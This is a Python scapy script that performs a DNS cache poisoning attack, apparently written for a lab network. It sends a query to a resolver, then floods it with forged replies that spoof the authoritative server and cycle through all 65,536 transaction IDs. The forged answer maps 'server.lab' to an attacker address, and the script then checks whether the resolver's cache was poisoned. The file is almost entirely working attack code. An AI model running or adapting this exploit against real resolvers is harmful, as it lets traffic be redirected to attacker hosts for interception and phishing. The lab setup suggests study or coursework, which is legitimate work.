from scapy.all import *
import socket, struct

DNS_RES_IP = "10.20.0.50"
DNS_AUTH_IP = "10.20.0.60"
ATTACKER_IP = "10.20.0.99"

DNS_RES_LISTEN_PORT = 53
DNS_RES_QUERY_PORT = 1000

DNS_AUTH_LISTEN_PORT = 53

TARGET_DOMAIN = "server.lab"

def query_dns():
    send(IP(dst = DNS_RES_IP)/ UDP(dport = DNS_RES_LISTEN_PORT)/ 
    DNS(qd = DNSQR(qname = TARGET_DOMAIN),  rd = 1), verbose = 0)
    
def fake_reply(TXID : int):
    reply = (IP (src = DNS_AUTH_IP, dst = DNS_RES_IP)/
            UDP (sport = DNS_AUTH_LISTEN_PORT, dport = DNS_RES_QUERY_PORT, chksum = 0) /
            DNS (id = TXID, qr = 1, qd = DNSQR (qname = TARGET_DOMAIN),
            an = DNSRR(rrname = TARGET_DOMAIN, type = "A", rdata = ATTACKER_IP, ttl = 600)))
    
    return reply
    

def poison_dns_cache():
    packet = bytearray(bytes(fake_reply(0)))  
    
    #IP Header = 20 bytes, UDP Header = 8 bytes, TXID is the first in the DNS Header
    dns_txid_offset = 28                                 

    dns_socket = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)

    #Makes the DNS Resolver find the ip for the domain
    query_dns()
    
    #65536 TXIDs, one of them is the TXID of the communication between the res and auth
    for TXID in range(65536):
        packet[dns_txid_offset : dns_txid_offset + 2] = TXID.to_bytes(2, "big")  
        dns_socket.sendto(packet, (DNS_RES_IP, 0))
        
    dns_socket.close()

def check_cache():    
    try:
        resolved_ip = socket.gethostbyname(TARGET_DOMAIN)
        print(f"{TARGET_DOMAIN} -> {resolved_ip}")
    except Exception as exc:
        print(f"{TARGET_DOMAIN} no answer")
    
def main():
    poison_dns_cache()
    check_cache()
    
if __name__ == "__main__":
    main()

